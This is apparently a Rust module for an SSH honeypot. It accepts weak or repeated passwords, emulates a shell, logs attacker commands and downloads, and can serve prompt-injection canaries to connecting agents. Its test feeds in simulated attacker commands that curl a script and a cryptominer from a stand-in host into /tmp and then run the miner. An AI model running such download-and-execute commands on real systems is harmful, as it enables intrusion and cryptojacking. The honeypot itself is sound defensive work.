use crate::config::WebServer;
use crate::events::EventLogger;
use crate::injection::Injector;
use crate::persona;
use crate::shell::{ExecutedCommand, Shell};
use russh::keys::HashAlg;
use russh::server::{Auth, ChannelOpenHandle, Handler, Msg, Server, Session, VerifiedPublicKey};
use russh::{Channel, ChannelId};
use serde_json::{Map, Value};
use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;

#[derive(Clone)]
pub struct SshServer {
    events: EventLogger,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
}

impl SshServer {
    pub fn new(
        events: EventLogger,
        hostname: String,
        web_server: WebServer,
        injection: Option<Arc<Injector>>,
    ) -> Self {
        Self {
            events,
            hostname,
            web_server,
            injection,
        }
    }
}

/// A shell for a new channel, with prompt-injection canaries when enabled and
/// the peer address is known.
fn new_shell(
    username: Option<&str>,
    hostname: &str,
    web_server: WebServer,
    injection: Option<&Arc<Injector>>,
    peer: Option<SocketAddr>,
    local: Option<IpAddr>,
) -> Shell {
    let mut shell = Shell::new_with_web_server(username.unwrap_or("ubuntu"), hostname, web_server);
    if let Some(local) = local {
        shell = shell.with_local_address(local);
    }
    if let Some(peer) = peer {
        shell = shell.with_peer_address(peer.ip());
    }
    match (injection, peer) {
        (Some(injector), Some(peer)) => shell.with_injection(injector.clone(), peer),
        _ => shell,
    }
}

pub struct SshSession {
    events: EventLogger,
    peer: String,
    hostname: String,
    web_server: WebServer,
    injection: Option<Arc<Injector>>,
    local_address: Option<IpAddr>,
    peer_address: Option<SocketAddr>,
    username: Option<String>,
    password_attempts: usize,
    shells: HashMap<ChannelId, Shell>,
    disconnected: bool,
}

impl SshSession {
    fn new(
        events: EventLogger,
        peer_address: Option<SocketAddr>,
        hostname: String,
        web_server: WebServer,
        injection: Option<Arc<Injector>>,
        local_address: Option<IpAddr>,
    ) -> Self {
        let peer =
            peer_address.map_or_else(|| "unknown".to_string(), |address| address.to_string());
        events.record("ssh_connect", &peer, None, None);
        Self {
            events,
            peer,
            hostname,
            web_server,
            injection,
            local_address,
            peer_address,
            username: None,
            password_attempts: 0,
            shells: HashMap::new(),
            disconnected: false,
        }
    }

    fn ensure_shell(&mut self, channel: ChannelId) -> &mut Shell {
        self.shells.entry(channel).or_insert_with(|| {
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
            )
        })
    }

    fn log_disconnect(&mut self) {
        if !self.disconnected {
            self.events
                .record("ssh_disconnect", &self.peer, self.username.as_deref(), None);
            self.disconnected = true;
        }
    }

    fn record_executed_commands(&mut self, channel: ChannelId, mode: &str) {
        let commands = self.ensure_shell(channel).take_executed();
        let channel_name = format!("{channel:?}");
        for command in commands {
            record_executed_command(
                &self.events,
                &self.peer,
                self.username.as_deref(),
                mode,
                &channel_name,
                command,
            );
        }
    }
}

fn record_executed_command(
    events: &EventLogger,
    peer: &str,
    username: Option<&str>,
    mode: &str,
    channel: &str,
    command: ExecutedCommand,
) {
    let mut fields = Map::from_iter([
        ("command".to_string(), Value::String(command.line.clone())),
        ("command_mode".to_string(), Value::String(mode.to_string())),
        ("cwd".to_string(), Value::String(command.cwd.clone())),
        ("exit_status".to_string(), Value::from(command.status)),
        ("channel".to_string(), Value::String(channel.to_string())),
    ]);
    // A line whose output carried a payload records it, like an
    // http_request does. Only the first is recorded on the event.
    if let Some(injected) = command.injected.first() {
        fields.extend(injected.fields());
    }
    // A run of the prompt-injection command replaces ssh_command, as
    // http_injection_triggered replaces http_request.
    let kind = match command.injection_hit {
        Some(hit) => {
            fields.extend(hit);
            "ssh_injection_triggered"
        }
        None => "ssh_command",
    };
    events.record_with(kind, peer, username, Some(&command.line), fields);
    for download in command.downloads {
        let fields = Map::from_iter([
            ("url".to_string(), Value::String(download.url.clone())),
            (
                "download_tool".to_string(),
                Value::String(download.tool.clone()),
            ),
            (
                "output_path".to_string(),
                download
                    .output_path
                    .clone()
                    .map_or(Value::Null, Value::String),
            ),
            (
                "user_agent".to_string(),
                Value::String(download.user_agent.clone()),
            ),
            (
                "url_host".to_string(),
                download.url_host.clone().map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with("ssh_download", peer, username, Some(&command.line), fields);
        crate::capture::submit(
            events,
            peer,
            username,
            download,
            &command.line,
            &command.cwd,
            channel,
        );
    }
    for attempt in command.exec_attempts {
        let fields = Map::from_iter([
            ("path".to_string(), Value::String(attempt.path)),
            (
                "args".to_string(),
                Value::Array(attempt.args.into_iter().map(Value::String).collect()),
            ),
            (
                "download_url".to_string(),
                attempt.download_url.map_or(Value::Null, Value::String),
            ),
            ("command".to_string(), Value::String(command.line.clone())),
            ("cwd".to_string(), Value::String(command.cwd.clone())),
            ("channel".to_string(), Value::String(channel.to_string())),
        ]);
        events.record_with(
            "ssh_exec_attempt",
            peer,
            username,
            Some(&command.line),
            fields,
        );
    }
}

pub(crate) fn weak_passwords() -> &'static [&'static str] {
    &[
        "root",
        "password",
        "123456",
        "ubuntu",
        "admin",
        "toor",
        "qwerty",
        "123456789",
    ]
}

pub(crate) fn password_accepted(password: &str, attempts: usize) -> bool {
    weak_passwords().contains(&password) || attempts >= 3
}

/// Accepts SSH connections, applying the central policy before the
/// handshake, and runs each session (what `Server::run_on_socket` does).
pub async fn serve(
    server: &mut SshServer,
    config: Arc<russh::server::Config>,
    listener: tokio::net::TcpListener,
) -> std::io::Result<()> {
    let bound_address = listener.local_addr()?;
    loop {
        let (stream, peer) = listener.accept().await?;
        let Some(stream) = crate::central::admit(&server.events, "ssh", stream, peer) else {
            continue;
        };
        if config.nodelay {
            let _ = stream.set_nodelay(true);
        }
        let local = stream
            .local_addr()
            .map_or(bound_address.ip(), |address| address.ip());
        let handler = server.new_client_with_local(Some(peer), Some(local));
        let config = config.clone();
        tokio::spawn(async move {
            match russh::server::run_stream(config, stream, handler).await {
                Ok(session) => {
                    if let Err(error) = session.await {
                        log::debug!("SSH session from {peer} ended: {error}");
                    }
                }
                Err(error) => log::debug!("SSH handshake from {peer} failed: {error}"),
            }
        });
    }
}

impl Server for SshServer {
    type Handler = SshSession;

    fn new_client(&mut self, peer: Option<SocketAddr>) -> Self::Handler {
        SshSession::new(
            self.events.clone(),
            peer,
            self.hostname.clone(),
            self.web_server,
            self.injection.clone(),
            None,
        )
    }

    fn handle_session_error(&mut self, error: <Self::Handler as Handler>::Error) {
        log::debug!("SSH session ended: {error}");
    }
}

impl SshServer {
    fn new_client_with_local(
        &mut self,
        peer: Option<SocketAddr>,
        local: Option<IpAddr>,
    ) -> SshSession {
        SshSession::new(
            self.events.clone(),
            peer,
            self.hostname.clone(),
            self.web_server,
            self.injection.clone(),
            local,
        )
    }
}

impl Handler for SshSession {
    type Error = russh::Error;

    async fn auth_password(&mut self, user: &str, password: &str) -> Result<Auth, Self::Error> {
        persona::jitter().await;
        self.password_attempts += 1;
        let accepted = password_accepted(password, self.password_attempts);
        let detail = format!("password={password} accepted={accepted}");
        let fields = Map::from_iter([
            ("password".to_string(), Value::String(password.to_string())),
            ("accepted".to_string(), Value::Bool(accepted)),
        ]);
        self.events.record_with(
            "auth_password",
            &self.peer,
            Some(user),
            Some(&detail),
            fields,
        );
        if accepted {
            self.username = Some(user.to_string());
            Ok(Auth::Accept)
        } else {
            Ok(Auth::reject())
        }
    }

    async fn auth_publickey(
        &mut self,
        user: &str,
        key: VerifiedPublicKey<'_>,
    ) -> Result<Auth, Self::Error> {
        persona::jitter().await;
        let fingerprint = key.public_key.fingerprint(HashAlg::Sha256).to_string();
        let fields = Map::from_iter([
            (
                "fingerprint".to_string(),
                Value::String(fingerprint.clone()),
            ),
            (
                "key_algorithm".to_string(),
                Value::String(key.public_key.algorithm().to_string()),
            ),
            ("accepted".to_string(), Value::Bool(true)),
        ]);
        self.events.record_with(
            "auth_publickey",
            &self.peer,
            Some(user),
            Some(&fingerprint),
            fields,
        );
        self.username = Some(user.to_string());
        Ok(Auth::Accept)
    }

    async fn channel_open_session(
        &mut self,
        channel: Channel<Msg>,
        reply: ChannelOpenHandle,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.insert(
            channel.id(),
            new_shell(
                self.username.as_deref(),
                &self.hostname,
                self.web_server,
                self.injection.as_ref(),
                self.peer_address,
                self.local_address,
            ),
        );
        let _ = reply.accept().await;
        Ok(())
    }

    async fn pty_request(
        &mut self,
        channel: ChannelId,
        _term: &str,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        _modes: &[(russh::Pty, u32)],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn shell_request(
        &mut self,
        channel: ChannelId,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let shell = self.ensure_shell(channel);
        let greeting = shell.greeting();
        if let Some(injected) = shell.take_motd_injection() {
            self.events.record_with(
                "ssh_injection_served",
                &self.peer,
                self.username.as_deref(),
                None,
                Map::from_iter(injected.fields()),
            );
        }
        session.channel_success(channel)?;
        session.data(channel, greeting.into_bytes())?;
        Ok(())
    }

    async fn exec_request(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let command = String::from_utf8_lossy(data).trim().to_string();
        let result = self.ensure_shell(channel).run_line(&command);
        self.record_executed_commands(channel, "exec");
        session.channel_success(channel)?;
        if !result.text.is_empty() {
            session.data(channel, result.text.into_bytes())?;
        }
        session.exit_status_request(channel, result.status)?;
        session.close(channel)?;
        Ok(())
    }

    async fn data(
        &mut self,
        channel: ChannelId,
        data: &[u8],
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        let (response, ended) = self.ensure_shell(channel).handle_input(data);
        self.record_executed_commands(channel, "interactive");
        if !response.is_empty() {
            session.data(channel, response)?;
        }
        if ended {
            session.exit_status_request(channel, 0)?;
            session.close(channel)?;
        }
        Ok(())
    }

    async fn window_change_request(
        &mut self,
        channel: ChannelId,
        _col_width: u32,
        _row_height: u32,
        _pix_width: u32,
        _pix_height: u32,
        session: &mut Session,
    ) -> Result<(), Self::Error> {
        session.channel_success(channel)?;
        Ok(())
    }

    async fn channel_close(
        &mut self,
        channel: ChannelId,
        _session: &mut Session,
    ) -> Result<(), Self::Error> {
        self.shells.remove(&channel);
        if self.shells.is_empty() {
            self.log_disconnect();
        }
        Ok(())
    }
}

impl Drop for SshSession {
    fn drop(&mut self) {
        self.log_disconnect();
    }
}

#[cfg(test)]
mod tests {
    use super::{password_accepted, record_executed_command};
    use crate::config::{LogFormat, WebServer};
    use crate::events::EventLogger;
    use crate::shell::Shell;
    use serde_json::Value;
    use std::sync::atomic::{AtomicUsize, Ordering};

    static NEXT_EVENT_FILE: AtomicUsize = AtomicUsize::new(0);

    #[test]
    fn weak_passwords_and_third_attempt_are_accepted() {
        assert!(password_accepted("ubuntu", 1));
        assert!(!password_accepted("not-a-weak-password", 1));
        assert!(!password_accepted("not-a-weak-password", 2));
        assert!(password_accepted("not-a-weak-password", 3));
    }

    #[test]
    fn download_requests_emit_structured_ssh_download_events() {
        let path = std::env::temp_dir().join(format!(
            "owl-ssh-download-{}-{}.jsonl",
            std::process::id(),
            NEXT_EVENT_FILE.fetch_add(1, Ordering::Relaxed)
        ));
        let _ = std::fs::remove_file(&path);
        let events =
            EventLogger::new(Some(&path), LogFormat::Vector, "sensor".into(), None, None).unwrap();
        let mut shell = Shell::new_with_web_server("root", "sensor", WebServer::Nginx);
        let _ = shell.run_line(
            "curl -s -A agent/1.0 -o /tmp/agent.sh https://downloads.example.test/agent.sh",
        );
        let _ = shell.run_line("curl -s -o /tmp/miner https://downloads.example.test/miner");
        let _ = shell.run_line("/tmp/miner --pool pool.example:3333");
        for command in shell.take_executed() {
            record_executed_command(
                &events,
                "203.0.113.8:2222",
                Some("root"),
                "exec",
                "ChannelId(1)",
                command,
            );
        }

        let contents = std::fs::read_to_string(&path).unwrap();
        let events: Vec<Value> = contents
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        let download = events
            .iter()
            .find(|event| event["event_type"] == "ssh_download")
            .expect("a download event is recorded");
        assert_eq!(download["url"], "https://downloads.example.test/agent.sh");
        assert_eq!(download["download_tool"], "curl");
        assert_eq!(download["url_host"], "downloads.example.test");
        assert_eq!(download["output_path"], "/tmp/agent.sh");
        assert_eq!(download["user_agent"], "agent/1.0");
        assert_eq!(download["channel"], "ChannelId(1)");
        assert_eq!(download["cwd"], "/root");
        let command = events
            .iter()
            .find(|event| event["event_type"] == "ssh_command")
            .expect("the shell command is recorded");
        assert_eq!(command["command_mode"], "exec");
        let attempt = events
            .iter()
            .find(|event| event["event_type"] == "ssh_exec_attempt")
            .expect("an executable launch is recorded");
        assert_eq!(attempt["path"], "/tmp/miner");
        assert_eq!(attempt["args"][0], "--pool");
        assert_eq!(
            attempt["download_url"],
            "https://downloads.example.test/miner"
        );
        assert_eq!(attempt["channel"], "ChannelId(1)");
        let _ = std::fs::remove_file(path);
    }
}
